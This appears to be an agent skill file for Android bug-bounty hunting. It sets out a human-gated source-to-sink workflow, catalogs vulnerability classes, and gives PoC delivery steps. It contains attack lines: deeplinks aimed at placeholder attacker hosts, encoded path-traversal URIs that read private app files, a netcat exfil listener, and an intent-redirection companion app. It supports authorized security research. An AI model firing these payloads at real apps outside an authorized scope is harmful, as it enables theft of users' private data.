---
name: android-oversecured-method
description: Use when hunting for vulnerabilities in an Android app (APK/AAB) for a bug bounty, pentest, or research — Bugcrowd/HackerOne/GPSRP/Samsung. Sergei Toshin (Oversecured) systematic source-to-sink method: map the exported attack surface, trace untrusted IPC input to dangerous sinks, build a PoC. Includes OVAA practice cheatsheet.
---

# Android app vuln hunting — Sergei Toshin / Oversecured method (jacob)

Sergey Toshin (@_bagipro, founder of Oversecured) built his track record — #1 in Samsung MRP and Google Play Security Reward Program, 186+ CVEs, $1M+ in bounties — on one repeatable idea: **decompile the app, read it like the scanner does (line by line), and trace untrusted input from an entry point (source) to a dangerous operation (sink).** Almost every high-value Android app bug is a *source → sink* path with missing or weak validation in the middle. This skill is that method, plus the concrete PoC patterns and the OVAA practice loop.

Use this whenever the target is an Android app. For the exploit recipes proven against Oversecured's own vulnerable app, see `references/ovaa-exploitation-cheatsheet.md`. For the canonical Oversecured articles behind each class, see `references/oversecured-articles.md`.

---

## Phase 0 — the human ratchets; then the rig engine enumerates

**RED LIGHT until `/begin`.** You do not self-start a hunt. The human drives the phase ratchet —
`/arm <target>` → `/hunt` → `/android-oversecured-method [surface]` (sets this as the active
method) → `/begin` (goes green). Follow the PHASE the kernel reports; never arm the target, pick the
method, or fire a probe on your own. At **METHOD** (method set, before `/begin`) you may do the
static prep below — it touches only local decompiled files, no target.

Do not hand-grep from memory. The rig **enumerates every known source→sink angle** so nothing
decays out of context over a long session; your reasoning then goes deep on each candidate (the
engine finds what we *define*; you discover what we can't — chains, bypasses, reachability).

```sh
# decompile (apktool for manifest+res, jadx for Java), then — the method must be armed (via /method)
# or enumerate.sh refuses with "no method armed":
rig/android/enumerate.sh <apktool_dir|AndroidManifest.xml> <jadx_java_tree> <target_name> [res_dir] [--target-sdk N]
```
It runs `preflight.py` (**build-type gate** — if the app is React Native / Hermes / Flutter /
Xamarin / Cordova / Unity, the real logic is NOT in Java; it records "partially blind here, pivot to
that layer" so a quiet Java scan is never misread as "no bug") → `surface-map.py` (sources; own code =
manifest package **+ the Application/launcher namespace**, so `com.example.transit` ships `com.example.transit.*` and
both count) → `sink-scan.py` (regex sink core over own namespaces + jadx `defpackage/`) →
**`dataflow.py`** (real source→sink PATHS, see below) → `correlate.py --paths` → `seed-ledger.py`
(OPEN rows in `targets/<name>/LEDGER-android.tsv`).

### Path engine (v3, handoff 02) — a lead is a path, not a dangerous call in the right file
`dataflow.py` merges two engines into `targets/<t>/paths.json`:
- **FlowDroid** (inter-procedural, on the APK — `targets/<t>/apk/base.apk` or `APK=`): follows
  `getIntent()`/`getData()`/`get*Extra()` through helpers (OVAA `onActivityResult → FileUtils.copyToCache →
  openInputStream`). Filters: the taint must reach the *dangerous argument* (rawQuery's SQL, not its
  bind-args); `setResult` counts only for the whole `getIntent()`; C5 needs the Intent *object* from outside
  (an app-built explicit Intent carrying a tainted extra is not redirection). SPARK call graph; on the Soot
  "VarNode of type boolean" crash it falls back to CHA, and on an ARSC parse failure it strips resources.
  Big apps are slow: example-target took 33 min / 9.5 GB with CHA and hit the solver cap (partial results).
  `NO_FLOWDROID=1` skips it; `FD_TIMEOUT` caps it. Results are cached by APK sha256 in `.cache/flowdroid/`.
- **semgrep taint** (intra-method, any java tree, no APK needed; rules generated from `SPEC` in
  `dataflow.py` → `dataflow/taint-rules.yml`): also seeds framework-method *parameters* FlowDroid cannot —
  provider `selection`/`call()` args, `shouldOverrideUrlLoading` url, authenticator `options`,
  `onActivityResult` data, `getCallingPackage()` compares. This is the floor when FlowDroid can't run.

Every lead carries a **basis**: `path` (entry component → source file:line → hops → sink file:line;
confidence from the entry: exported / deeplink / exported provider = **high**, internal or helper =
**medium**), `pattern` (regex only — for flow classes this is **low**, a place to look, not seeded to the
ledger by default; non-flow classes like hardcoded keys, trust-all TLS and log leaks keep their confidence
because the pattern *is* the bug), or `fact` (manifest: allowBackup, grant-chain provider, exported
third-party SDK component). **Frida gate (finding 7):** a lead becomes high from device evidence only via
a PASS `prove-android.py --frida-script … --lead-key <class>@<anchor_file>` bundle; `correlate.py
--evidence targets/<t>/evidence` applies it. A PASS without a sink hook, or a bundle for another lead,
promotes nothing.

### Per-lead checklist (do this for every OPEN row before probing)
1. **Reachable?** Read the path's entry. Exported / BROWSABLE deeplink / exported provider = any app or a
   web page. `internal` = only via another bug (redirect, grant chain), so name that bug or BLOCK the row.
   `via <Class>` = reached through `new <Class>(…)` in that component; confirm that the component installs it
   on the path you care about. Check `permission=` on the entry.
2. **Validation bypassable?** Walk the hops between source and sink. Any `startsWith`/`endsWith`/
   `contains` host check, `getCanonicalPath`, allow-list or signature check? Try the class-3 bypasses
   (trailing dot, userinfo, `..%2F`). A canonicalize + exact-match check usually kills the lead, so CLOSE it
   SAFE with that reasoning.
3. **Chainable?** Does the sink's output feed another class (C5 → non-exported provider with
   `grantUriPermissions` = C_uri_grant_flags; C_setresult_intent + grant flags; deeplink → internal
   WebView)? The engine does **not** stitch paths across components yet, so you are the ICC stitcher.
   Write the chain in the ledger row.

Once the human runs `/begin`, the `ledger-guard` Stop hook (armed on the active hunt, not by
seeding) refuses to end the session while any `OPEN`/`TESTING`/`CANDIDATE` row remains — that is
what forces "test every angle." Treat each row as a **hypothesis to probe**, never a finding: a
finding requires the verify gate (Phase 5). Probe through the MCP verbs, not the raw scripts by hand
(see the EXIT gate).

The class catalog below is the reference the engine is built from — use it to reason about each
seeded candidate (is the host check bypassable? is the extra actually reached? can A chain into B?).

---

## The method (5 phases)

1. **Acquire & unpack.** Get the APK (or split APKs / AAB → universal APK). Decompile to readable Java + resources.
   - `apktool d app.apk -o app_apktool`  → smali + **decoded AndroidManifest.xml** + res.
   - `jadx -d app_jadx app.apk` (or `jadx-gui`) → Java source for reading logic.
   - **Check the build type first** (`preflight.py`, run by `enumerate.sh`): React Native/Hermes, Flutter, Xamarin, Cordova, Unity apps keep their logic in JS bundles / Dart / .NET / native `.so`, not Java — a quiet Java scan there means "pivot to that layer," not "clean."
   - Note `targetSdkVersion` (in manifest / apktool `apktool.yml`) — it changes exported-by-default rules and file-access behavior.

2. **Map the attack surface (find the SOURCES).** The manifest is the map. Enumerate everything an *external* app or a *web link* can reach — that is the entire remote/local attack surface. See "Source catalog" below.

3. **Trace to a SINK (taint analysis).** For each source, follow the tainted value through the code to a dangerous operation. The bug lives in the gap where validation is missing or bypassable. See "Sink catalog" and "Vulnerability classes."

4. **Build the PoC.** Reachable-by-shell things (deeplinks, exported activities/services/receivers with primitive extras, exported providers) → `adb shell am ...` / `content`. Anything needing a Parcelable/Serializable extra, a returned activity result, a matching custom permission, a nested Intent, or an implicit-intent interception → a small **malicious companion app**. See "PoC delivery."

5. **Validate & report.** Prove each candidate through the rig's verify gate: `hunt_probe` reproduces it on a device/emulator and captures impact (creds exfiltrated, arbitrary file read/write/delete, code exec); `hunt_confirm_finding` must then survive an independent reproduce before it is a finding. Then write it for the program. See the "EXIT gate" and "Reporting."

---

## Source catalog — where untrusted input enters an Android app

Grep the manifest and code for every one of these. Each is a potential entry point.

- **Exported activities** — `android:exported="true"`, or ANY component with an `<intent-filter>` on `targetSdk < 31` (implicitly exported). `getIntent()` is attacker-controlled.
- **Deeplinks / app links** — `<data android:scheme=.. android:host=..>` inside a VIEW/BROWSABLE filter. Reachable from a **web page** (drive-by), not just other apps. `getData()`, `getQueryParameter()`.
- **Exported services** — `startService`/`bindService` from any app. `onStartCommand`/`onBind` intent is tainted.
- **Exported broadcast receivers** — attacker can send the broadcast; and the app *receiving* broadcasts from a non-protected action is spoofable.
- **Content providers** — `exported="true"` (direct query/openFile), or `exported="false"` **with `grantUriPermissions="true"`** (reachable via a grant chain — see class 2). Check `query/openFile/insert/update/delete` and any `<path-permission>` / `<grant-uri-permission>`.
- **Intent extras of dangerous types** — `getParcelableExtra` / `getSerializableExtra` / `getBundleExtra`: reading them unmarshals attacker bytes **in the victim process** (bug classes 6, 9, 10, 11).
- **Implicit intents the app SENDS** — `startActivityForResult`/`sendBroadcast`/`bindService` with an action but no explicit component can be **intercepted** by a malicious app that registers the same action (classes 5, 7). This is a *source in reverse* — attacker controls the returned data / receives the sent data.
- **Custom permissions** — a `signature`/`normal` permission that gates a component, or one **defined but declared too late** (install-order race), can be held by a malicious app. Check `protectionLevel`.
- **World-readable/writable files & IPC on disk** — `/sdcard`, external cache, MODE_WORLD_* prefs, dynamically loaded files (class "man-in-the-disk" + dynamic code loading).
- **WebViews** — any URL/HTML the app renders, especially with `setJavaScriptEnabled`, `addJavascriptInterface`, `setAllowFileAccess*`.

## Sink catalog — dangerous operations to trace toward

- File I/O with an attacker-influenced path → **arbitrary file read/write/delete/overwrite** (`new File(...)`, `openFileOutput`, `FileOutputStream`, `openInputStream`).
- `WebView.loadUrl` / `loadData` with attacker URL/HTML + weak settings → **local file theft, XSS-to-native, JS bridge abuse**.
- `startActivity`/`sendBroadcast` of an **attacker-supplied Intent** → **intent redirection / confused deputy** (reach non-exported components with the app's privileges).
- `getParcelableExtra`/`getSerializableExtra` / `Bundle` unmarshalling → **native memory corruption, arbitrary-class instantiation, logic gadgets** (readObject) in-process.
- `DexClassLoader`/`PathClassLoader`/`createPackageContext(CONTEXT_INCLUDE_CODE)`/`System.load` on attacker-influenced input → **arbitrary code execution**.
- `Runtime.exec` / native calls with tainted args → command injection.
- SQL built from tainted strings in a provider → SQLi.
- Crypto with hardcoded keys / static IV → **broken confidentiality** (decrypt everything).
- Any log/broadcast/URL that carries secrets → **information leak**.

---

## High-yield vulnerability classes (spot-in-code → PoC pattern)

1. **Deeplink parameter → sensitive sink.** A `getQueryParameter("url"/"redirect"/"file")` value flows into `loadUrl`, a network call, `setLoginUrl`, or file logic with no allow-list. *Spot:* VIEW/BROWSABLE filter + `getQueryParameter`. *PoC:* `am start -a android.intent.action.VIEW -d "scheme://host/path?url=http://evil"`.

2. **Non-exported provider via `grantUriPermissions` chain.** Provider is `exported="false"` but `grantUriPermissions="true"`, and an exported activity **redirects an attacker Intent** (echoes it via `setResult`, or `startActivity`s it). The system transfers the app's URI access to the attacker. *Spot:* `grantUriPermissions="true"` + any activity that passes an Intent/URI through. *PoC:* companion app sends a content-URI + `FLAG_GRANT_READ_URI_PERMISSION` through the exported activity, reads it back in `onActivityResult`.

3. **Weak host/URL validation.** `host.endsWith("example.com")`, `startsWith`, `contains`, or naive `Uri` parsing. *Bypass:* `evilexample.com`, `example.com.evil.com`, `foo@example.com`, userinfo/backslash/`\t` tricks, `http://example.com./` (trailing dot). *Spot:* string-based host checks instead of exact equality on a parsed host.

4. **WebView local-file exfiltration.** `setJavaScriptEnabled(true)` + `setAllowFileAccessFromFileURLs(true)`/`setAllowUniversalAccessFromFileURLs(true)`, then a `file://` URL is loadable → JS `fetch('file:///data/data/<pkg>/...')` reads private files and POSTs them out. *Spot:* those settings together + any path to `loadUrl` with attacker URL.

5. **Intent redirection (confused deputy).** Exported activity does `startActivity(getIntent().getParcelableExtra("next"))` (or `getBundleExtra`). Attacker nests an Intent aimed at a **non-exported** component (or a content-URI grant) → runs with the victim app's identity. *Spot:* `getParcelableExtra(...)` cast to Intent → `startActivity`. *PoC:* companion app, `outer.putExtra("redirect_intent", innerIntentToProtectedComponent)`.

6. **Implicit-intent interception / theft.** App sends an implicit `startActivityForResult` (e.g. `ACTION_PICK`) and trusts the returned URI (`openInputStream(data.getData())`), or sends an implicit intent carrying secrets. A malicious app registers the action and either returns a `file://`/`content://` pointing at the victim's own private files, or simply harvests the secret. *Spot:* implicit `startActivityForResult`/`sendBroadcast` with sensitive data or blind trust of the result.

7. **Insecure/spoofable broadcasts.** Sensitive data broadcast with a non-`protected-broadcast`, permissionless action (any app receives it); or a receiver acting on a spoofable action. *Spot:* `sendBroadcast(i)` with secrets in extras and no receiver permission.

8. **Serializable/Parcelable extra unmarshalling.** Reading `getSerializableExtra`/`getParcelableExtra` (or just `intent.getExtras().get(...)`, which unparcels the whole Bundle) deserializes attacker bytes in-process → `readObject` gadgets (file delete, SSRF), native `finalize`/free (memory corruption), `Class.forName`+Gson type confusion. *Spot:* any exported component that touches its extras Bundle at all.

9. **Content-provider path traversal.** `openFile` builds `new File(base, uri.getLastPathSegment())` or `uri.getPath()` with no canonicalization. *Bypass:* URL-encode the traversal so it survives as one segment: `content://auth/..%2F..%2F..%2Fdata%2Fdata%2F<pkg>%2Fshared_prefs%2Fx.xml`. *PoC:* `content read/write --uri`.

10. **Over-broad FileProvider paths.** `provider_paths.xml` with `<root-path path="/"/>` or `<external-path path="."/>` → the FileProvider can serve *any* file with the app's privileges once a URI is grantable. *Spot:* wide `path` values.

11. **Dynamic code loading / man-in-the-disk.** `DexClassLoader`/`System.load` from `/sdcard` or any world-writable path; loading a plugin package by name with `CONTEXT_IGNORE_SECURITY` (no signature check). Any app can plant the file/package → code exec in the victim. *Spot:* class-loading APIs with non-`getCodeCacheDir()` inputs; `createPackageContext(..., CONTEXT_INCLUDE_CODE|CONTEXT_IGNORE_SECURITY)`.

12. **Hardcoded secrets / weak crypto.** Keys, tokens, dev creds in `strings.xml`, `BuildConfig`, or code; `AES/ECB`, static IV, key == constant. *Spot:* `SecretKeySpec("literal")`, creds in resources, `.\@.*:.*@` URLs.

13. **Static leftovers.** Plaintext creds/URLs in `strings.xml`, `res/raw`, assets, `network_security_config`, debuggable=true, backup allowed. Always grep resources — free findings.

**Engine `--class` keys** — the numbers above are the *teaching* catalog; the tokens the engine seeds and that `hunt_probe --klass` / `prove-android.py --class` take are NOT those numbers. The map:
`C1_deeplink_param`, `C3_weak_host`, `C4_webview_file`, `C5_intent_redirect`, `C6_implicit_pick`, `C7_insecure_bcast`, `C8_deser_extras`, `C9_provider_traversal`, `C10_wide_fileprovider`, `C11_dyn_load`, `C12_crypto`, `C13_leftover_creds`, **plus engine-only keys** the catalog folds in: `C_uri_grant_flags` (**this is class 2's grant-chain — there is no `C2_*`**), `C_provider_openfile`, `C_provider_sqli`, `C_file_io`, `C_pendingintent`, `C_local_webserver`, `C_cmd`. adb-reachable keys fire via a `poc`; companion-app keys (C5/C6/C7/C8/C10 + `C_uri_grant_flags`/`C_pendingintent`/`C_cmd`) need a built APK.

**Catalog expansion (2026-11, cross-checked against the external Oversecured corpus — not just OVAA).** 17 more keys, so the engine now enumerates 36 classes. Each is proven detectable by `rig/android/selftest-catalog.sh` (one synthetic positive per class — the recall meter that measures against the real corpus, since OVAA exercises only ~18):
- **Transport / MITM:** `C_trustall_tls` (accept-all TrustManager/HostnameVerifier), `C_webview_ssl` (`onReceivedSslError`→`proceed()`), `C_cleartext` (manifest `usesCleartextTraffic`).
- **Local data exposure:** `C_world_perm` (`MODE_WORLD_*`), `C_mitd` (man-in-the-disk — load code/data from external storage), `C_log_leak` (secrets in logcat), `C_clipboard`, `C_zipslip` (zip path traversal → arbitrary write/RCE).
- **Manifest config (seeded from the manifest fact, no code sink):** `C_allow_backup`, `C_debuggable`, `C_task_hijack` (taskAffinity/launchMode — StrandHogg).
- **Web / crypto / misc:** `C_webview_debug` (`setWebContentsDebuggingEnabled`), `C_fragment_injection` (PreferenceActivity/`isValidFragment`), `C_firebase_open` (exposed firebaseio/appspot/storage), `C_insecure_random` (`setSeed`/`Random` for key/token/IV/OTP), `C_sticky_broadcast`, `C_insecure_biometric` (no CryptoObject — medium-confidence lead).
Manifest-config keys (`C_allow_backup`/`C_debuggable`/`C_cleartext`/`C_task_hijack`) are seeded straight from `AndroidManifest.xml`; the rest anchor to a code sink like their siblings.

**Toshin classes (2026-12, handoff 02; path-based, each with a positive + safe-twin fixture in
`rig/android/eval/corpus/writeups/`, tested by `rig/android/eval/test-dataflow.py`):**
`C_webview_auth_leak` (attacker URL → `loadUrl(url, authHeaders)` / `CookieManager.setCookie(url, …)`),
`C_share_stream` (`ACTION_SEND` `EXTRA_STREAM`/attacker Uri → `openInputStream` → copy = private-file theft),
`C_launchanywhere` (authenticator `options` → `putParcelable(KEY_INTENT, …)`), `C_provider_call` (exported
`call(method, arg, extras)` → file/SQL/intent sink), `C_calling_pkg_trust` (`getCallingPackage()`/`getReferrer()`
compared by string instead of a signature check), `C_setresult_intent` (`setResult(…, getIntent())` reflects
attacker grant flags), `C_provider_proxy` (provider passes an attacker Uri to `ContentResolver`),
`C_intent_scheme` (WebView/IPC url → `Intent.parseUri`), `C_sms_send`, and `C_sdk_exported` (an exported
third-party SDK component in the merged manifest: a fact to audit, medium).

---

## PoC delivery — how to actually fire each

**By `adb` shell (no companion app needed):**
```bash
# Deeplink
adb shell am start -a android.intent.action.VIEW -d "scheme://host/path?url=http://ATTACKER"
# Exported activity with a custom action + string/int extras
adb shell am start -n pkg/.Component -a some.ACTION --es key val --ei n 1 --ez flag true
# Exported service
adb shell am startservice -n pkg/.Svc -a some.ACTION --es file /sdcard/out.txt
# Broadcast
adb shell am broadcast -a some.ACTION --es payload x
# Exported / traversable content provider
adb shell content query  --uri content://authority/path
adb shell content read   --uri "content://authority/..%2F..%2Fpath"
adb shell content write  --uri "content://authority/..%2F..%2Fpath" < local
```
`am`/`content` **cannot** send Parcelable/Serializable extras, nested Intents, or receive activity results — for those, build a companion app.

**By companion app (Android Studio, minimal):** needed for classes 2, 5, 6, 7 (receive side), 8, and any custom-permission-gated component. Pattern: an `<activity>`/`<receiver>` registering the victim's implicit action, plus code that builds the malicious Intent (nested extras, grant flags, Serializable payloads) and reads results in `onActivityResult`. See the OVAA cheatsheet for working companion-app snippets per class.

---

## Tooling

- **Static:** `jadx`/`jadx-gui` (read Java), `apktool` (manifest + smali + res), `grep -rn` the decompiled tree for the source/sink APIs above, `nuclei`/`semgrep` mobile rules for a first pass.
- **Dynamic:** `adb` (`am`, `content`, `logcat`, `run-as`), a rooted device or AVD emulator, **Frida**/**objection** for hooking (bypass root/SSL-pin, dump crypto args, trace `openFile`), `mitmproxy`/Burp for traffic. `nc -lvnp 9001` as the exfil sink for PoCs.
- **This Mac now:** `git`, `adb`, `apktool`, `jadx`, `java` (openjdk), `nuclei`, `python3`, plus the sink-engine enrichers `semgrep` + `mobsfscan` are installed — so **Phase 0 + the static eval run today, no device needed**. Dynamic PoCs need the one-time device toolchain: Android `cmdline-tools` + a **rootable** AVD (Google-APIs/AOSP image, **not** a Play image — Frida needs `adb root`), `gradle` (for the companion scaffold), and `frida`/`objection`. See `rig/android/README.md` for the setup block.
- **The rig Android engine:** `rig/android/{preflight,surface-map,sink-scan,correlate,seed-ledger}.py` + `enumerate.sh` (preflight = build-type gate); companion scaffold `rig/android/companion/` (`gen-companion.py`). Probes route through the `hunt` MCP server (`hunt_enumerate` / `hunt_probe` / `hunt_propose_finding` / `hunt_confirm_finding`), which dispatches the `android` surface to `rig/verify/prove-android.py`. Regression/coverage: `skills/android-oversecured-method/eval/run-eval-android.py` (`--tier static|dynamic`, `--dataflow` = with paths); non-OVAA recall/precision: `rig/android/eval/corpus-eval.py --dataflow` (write-up fixtures, InsecureBankv2, example-target; labels in `eval/corpus/corpus.json`, before-numbers in `baseline-before.json`).

## Practice loop — OVAA (mastery target)

Oversecured Vulnerable Android App: 18 bugs spanning every class above. Repo `oversecured/ovaa` (local copy at `~/bugcrowd/practice/ovaa/ovaa-src`). The full worked solution for all 18 — vulnerable code location, exact `am`/companion-app PoC, and impact — is in **`references/ovaa-exploitation-cheatsheet.md`**. Drill: read a component cold, predict the source→sink and the PoC, then check against the cheatsheet. Repeat until every class is reflex.

## EXIT gate (terminal step — no bundle, no finding)

Once green (`/begin`), probe through the `hunt` MCP server — never the raw scripts by hand. The
server scope-gates every call, counts/caps probes, writes the canonical bundle, and enforces the
§3.4 disprove pass. Per ledger row:

1. `hunt_enumerate` → the OPEN/TESTING rows for the armed target+surface.
2. `hunt_probe` fires ONE test on the `android` oracle: pass `row`, `label`, `klass`,
   `expect_marker`, and either `poc` (adb-reachable) or `companion_apk`+`launch` (companion
   classes); add `host` for a network-reachable class so the scope gate runs. A missing device/APK
   returns `blocked` + the exact blocker — mark the row BLOCKED (`hunt_block`), never drop it.
3. `hunt_propose_finding` opens a CANDIDATE — accepted only if the probe bundle's verdict passed.
4. `hunt_confirm_finding` promotes it to a finding ONLY if it survives an independent reproduce.

```jsonc
// hunt_probe — adb-reachable (provider traversal)
{ "row":"A3", "label":"prov-traversal", "klass":"C9_provider_traversal",
  "poc":"content read --uri 'content://AUTH/..%2F..%2Fdata%2Fdata%2FPKG%2Fshared_prefs%2Fx.xml'",
  "expect_marker":"password" }
// hunt_probe — companion (intent redirection); build the APK first:
//   rig/android/companion/gen-companion.py --class C5_intent_redirect --victim-pkg PKG --component COMP --out /tmp/evil
//   (cd /tmp/evil && gradle assembleDebug)
{ "row":"A7", "label":"intent-redirect", "klass":"C5_intent_redirect",
  "companion_apk":"/tmp/evil/app/build/outputs/apk/debug/app-debug.apk",
  "launch":"am start -n rig.companion/.Evil", "expect_marker":"RIG_COMPANION" }
```
The oracle each verb dispatches to is `rig/verify/prove-android.py` (scope-gate → reproduce on
device → evidence bundle, mirroring `prove.py` for web). You can run it directly for an offline
dry-run, but live probing goes through the verbs above. No device attached → a `BLOCKED` bundle
naming the exact blocker, so the row closes honestly (never silently dropped).

## Reporting (Bugcrowd)

- Lead with **impact + who can trigger it** (remote web link / any installed app / physical). Rank via the program's VRT.
- Give the **exact repro**: the `am` command or the companion-app APK + steps, on a stated Android version.
- Show the **root cause in code** (the missing/weak validation) and a concrete fix (exact-match host check, `exported="false"`, canonicalize paths, remove grant, signature-permission, no dynamic loading from shared storage).
- One vuln class per report; note chains (e.g. grant chain → provider dump) explicitly.
